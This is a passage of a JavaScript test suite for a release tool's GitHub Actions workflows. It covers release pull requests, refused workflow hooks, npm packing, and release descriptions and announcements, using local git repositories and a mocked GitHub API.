      workflows: { "publish-docs.yml": docsWorkflow("  workflow_dispatch:") },
    });
    repo.change("app", "minor", "Add a feature.");
    const cut = repo.cut("pull-request");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(
      repo.subject("intentional-release/next"),
      "chore(release): app 1.1.0",
    );
    assert.equal(cut.outputs["hooks-refused"], "true");
    const body = readFileSync(cut.outputs["pull-request-body"], "utf8");
    assert.match(
      body,
      /^> \[!WARNING\]\n> version\.yml will not tag this release once it is merged/,
    );
    assert.match(body, /does not declare workflow_call/);
    assert.match(body, /Merge this pull request when you want to release\./);

    repo.change(null, null, "ci: let run-docs.yml call the docs workflow", {
      ".github/workflows/publish-docs.yml": callable,
    });
    const fixed = repo.cut("pull-request");
    assert.equal(fixed.status, 0, fixed.stdout + fixed.stderr);
    assert.equal(fixed.outputs["hooks-refused"], "false");
    assert.match(
      readFileSync(fixed.outputs["pull-request-body"], "utf8"),
      /^Merge this pull request when you want to release\./,
    );
  });

  test("on the release pull request route, tags nothing while the landed commit's hook is refused, and recovers through the fold", () => {
    const repo = repository({
      requiresPullRequests: true,
      hooks: [docsHook],
      workflows: { "publish-docs.yml": callable },
    });
    repo.change("app", "minor", "Add a feature.");
    assert.equal(repo.cut("pull-request").status, 0);
    // The hook's workflow breaks after intentional-release/next was rebuilt, and the
    // release pull request merges before version.yml rebuilds it.
    repo.change(null, null, "ci: start the docs on a tag push", {
      ".github/workflows/publish-docs.yml": docsWorkflow(
        "  workflow_call:\n  push:\n    tags: ['app-docs@*']",
      ),
    });
    const merge = (message) => {
      const directory = repo.checkout();
      ok("git", ["fetch", "--quiet", "origin", "intentional-release/next"], {
        cwd: directory,
      });
      ok("git", ["merge", "--quiet", "--no-ff", "FETCH_HEAD", "-m", message], {
        cwd: directory,
      });
      ok("git", ["push", "--quiet", "origin", "HEAD:main"], { cwd: directory });
    };
    merge("Merge intentional-release/next");
    const refused = repo.cut("pull-request");
    assert.equal(refused.status, 1, refused.stdout + refused.stderr);
    assert.match(refused.stdout, /starts on a tag push/);
    assert.match(refused.stdout, /land the fix with an intent/);
    assert.deepEqual(repo.tagsAt("main"), []);
    // Every later run refuses the same landed commit.
    assert.equal(repo.cut("pull-request").status, 1);

    // The fix lands with an intent, the next run folds it into the release,
    // and the release pull request merges again.
    repo.change("app", "patch", "Run the docs workflow in each release.", {
      ".github/workflows/publish-docs.yml": callable,
    });
    const fold = repo.cut("pull-request");
    assert.equal(fold.status, 0, fold.stdout + fold.stderr);
    assert.equal(fold.outputs["hooks-refused"], "false");
    assert.equal(fold.outputs.title, "chore(release): app 1.1.0");
    merge("Merge intentional-release/next again");
    const landed = repo.at("main");
    const cut = repo.cut("pull-request");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(cut.outputs.release, "1.1.0");
    assert.equal(repo.at("1.1.0^{commit}"), landed);
  });
});

describe("release.yml's packages", () => {
  test("packs each npm package from the folder the release model names", () => {
    const repo = repository();
    const directory = repo.checkout();
    const script = stepScript(
      readFileSync(join(directory, ".github/workflows/release.yml"), "utf8"),
      "Pack the npm packages",
    );
    const staged = join(repo.root, "staged");
    ok("bash", ["-e", "-c", script], {
      cwd: directory,
      env: { STAGED: staged, PACKAGES: JSON.stringify(["@example/app"]) },
    });
    assert.deepEqual(ok("ls", [join(staged, "npm")]).split("\n"), [
      "example-app-1.0.0.tgz",
    ]);
    const unknown = run("bash", ["-e", "-c", script], {
      cwd: directory,
      env: { STAGED: staged, PACKAGES: JSON.stringify(["@example/other"]) },
    });
    assert.notEqual(unknown.status, 0);
    assert.match(
      unknown.stderr,
      /names 0 package\.json files for @example\/other/,
    );
  });
});

describe("the release's description in release.yml", () => {
  test("names the units, targets and notes of the release at its tag", () => {
    const repo = repository();
    repo.change("app", "minor", "Add a feature.");
    assert.equal(repo.cut("direct").status, 0);
    const described = repo.describeRelease("1.1.0");
    assert.equal(described.status, 0, described.stdout + described.stderr);
    assert.deepEqual(JSON.parse(described.outputs.units), [
      { id: "app", version: "1.1.0", tag: "1.1.0" },
    ]);
    assert.deepEqual(JSON.parse(described.outputs.versions), { app: "1.1.0" });
    assert.deepEqual(JSON.parse(described.outputs.targets), [
      "github-release",
      "npm",
    ]);
    assert.equal(
      readFileSync(described.outputs.notes, "utf8"),
      "### Features\n\n- Add a feature.\n",
    );
  });

  test("uses the GitHub Release target's tag and notes when dispatch uses another tag", async (t) => {
    const repo = repository({ githubReleaseUnit: "app-docs" });
    repo.change("app", "patch", "Fix the app.");
    repo.change("app-docs", "minor", "Document the fix.");
    const cut = repo.cut("direct");
    assert.equal(cut.status, 0, cut.stdout + cut.stderr);
    assert.equal(cut.outputs.release, "1.0.1");

    const directory = repo.checkout(cut.outputs.release);
    const described = repo.describeRelease(cut.outputs.release, directory);
    assert.equal(described.status, 0, described.stdout + described.stderr);
    const tag = described.outputs["staging-tag"];
    assert.equal(tag, "app-docs@0.1.1");

    const stageWorkflow = JSON.parse(
      ok("yq", ["-o=json", ".", ".github/workflows/release.yml"], {
        cwd: directory,
      }),
    );
    const prepare = stageWorkflow.jobs.prepare.steps.find(
      (step) => step.name === "Prepare the staging folder and release notes",
    );
    const stageStep = stageWorkflow.jobs.stage.steps.find(
      (step) => step.id === "stage",
    );
    assert.equal(prepare.env.NOTES, `\${{ steps.describe.outputs.notes }}`);
    assert.equal(
      stageStep.with.release,
      `\${{ needs.prepare.outputs.staging-tag }}`,
    );
    const runnerTemp = join(repo.root, "runner");
    ok("bash", ["-e", "-c", prepare.run], {
      cwd: directory,
      env: {
        GITHUB_ENV: join(repo.root, "runner-env"),
        NOTES: described.outputs.notes,
        RUNNER_TEMP: runnerTemp,
      },
    });

    // Read back the draft request without sending anything to GitHub.
    const drafts = [];
    const api = "https://github.example";
    t.mock.method(globalThis, "fetch", async (url, { method, body }) => {
      const { pathname } = new URL(url);
      if (method === "POST" && pathname === "/repos/test/app/releases") {
        drafts.push(JSON.parse(body));
        return Response.json({
          id: 1,
          html_url: `${api}/test/app/releases/1`,
          upload_url: `${api}/uploads`,
        });
      }
      if (
        method === "GET" &&
        [
          "/repos/test/app/releases",
          "/repos/test/app/releases/1/assets",
        ].includes(pathname)
      ) {
        return Response.json([]);
      }
      assert.fail(`Unexpected request ${method} ${url}`);
    });
    const runnerPath = (value) =>
      value.replace(`\${{ runner.temp }}`, runnerTemp);
    await stage({
      release: tag,
      directory: runnerPath(stageStep.with.directory),
      notes: readFileSync(runnerPath(stageStep.with.notes), "utf8"),
      api,
      token: "test-token",
      repository: "test/app",
    });
    assert.equal(drafts.length, 1);
    const [draft] = drafts;
    assert.equal(draft.tag_name, tag);
    assert.match(draft.body, /^- Document the fix\.$/m);
    assert.doesNotMatch(draft.body, /Fix the app/);

    const announceWorkflow = JSON.parse(
      ok("yq", ["-o=json", ".", ".github/workflows/announce.yml"], {
        cwd: directory,
      }),
    );
    const announcement = announceWorkflow.jobs.announce.steps.find(
      (step) => step.id === "announcement",
    );
    const recipe = announceWorkflow.jobs.announce.steps.find(
      (step) => step.name === "Send the announcement",
    );
    assert.equal(
      announcement.env.NOTES,
      `\${{ steps.describe.outputs.notes }}`,
    );
    assert.equal(
      announcement.env.STAGING_TAG,
      `\${{ steps.describe.outputs.staging-tag }}`,
    );
    assert.equal(
      recipe.with["release-url"],
      `\${{ steps.announcement.outputs.url }}`,
    );
    assert.equal(recipe.with.notes, `\${{ steps.announcement.outputs.notes }}`);
    const output = join(repo.root, "announcement-output");
    ok("bash", ["-e", "-c", announcement.run], {
      cwd: directory,
      env: {
        GITHUB_OUTPUT: output,
        GITHUB_REPOSITORY: "test/app",
        GITHUB_SERVER_URL: api,
        NOTES: described.outputs.notes,
        STAGING_TAG: tag,
        TARGETS: described.outputs.targets,
      },
    });
    const url = readFileSync(output, "utf8").match(/^url=(.+)$/m)?.[1];
    assert.equal(url, `${api}/test/app/releases/tag/app-docs%400.1.1`);
    assert.equal(outputsOf(output).notes, draft.body);
  });

  test("a release that carries only app-docs carries no target", () => {
    const repo = repository();
    repo.change("app-docs", "patch", "Fix the docs.");
    assert.equal(repo.cut("direct").status, 0);
    const described = repo.describeRelease("app-docs@0.1.1");
    assert.equal(described.status, 0, described.stdout + described.stderr);
    assert.deepEqual(JSON.parse(described.outputs.targets), []);
    assert.equal(described.outputs["staging-tag"], "app-docs@0.1.1");
    assert.match(
      readFileSync(described.outputs.notes, "utf8"),
      /^- Fix the docs\.$/m,
    );
  });

  test("refuses a run that is not at the release's tag", () => {
    const repo = repository();
    repo.change("app", "minor", "Add a feature.");
    assert.equal(repo.cut("direct").status, 0);
    const described = repo.describeRelease("1.1.0", repo.checkout("main^"));
    assert.equal(described.status, 1);
    assert.match(described.stderr, /Run it at the release's tag/);
  });

  test("refuses a tag that is not the release's version tag", () => {
    const repo = repository();
    repo.change("app", "patch", "Fix the app.");
    repo.change("app-docs", "minor", "Document the fix.");
    assert.equal(repo.cut("direct").status, 0);
    const described = repo.describeRelease("app-docs@0.1.1");
    assert.equal(described.status, 1);
    assert.match(
      described.stderr,
      /app-docs@0\.1\.1 is not this release's version tag: that is the tag of its first release unit, 1\.0\.1/,
    );
  });

  test("refuses a release that intentional verify refuses", () => {
    const repo = repository();
    // A tag Intentional did not make.
    ok("git", ["tag", "--annotate", "2.0.0", "--message", "by hand"], {
      cwd: repo.seed,
    });
    ok("git", ["push", "--quiet", "origin", "2.0.0"], { cwd: repo.seed });
    const described = repo.describeRelease("2.0.0");
    assert.equal(described.status, 1);
    assert.match(described.stderr, /intentional verify refuses 2\.0\.0/);
  });
});
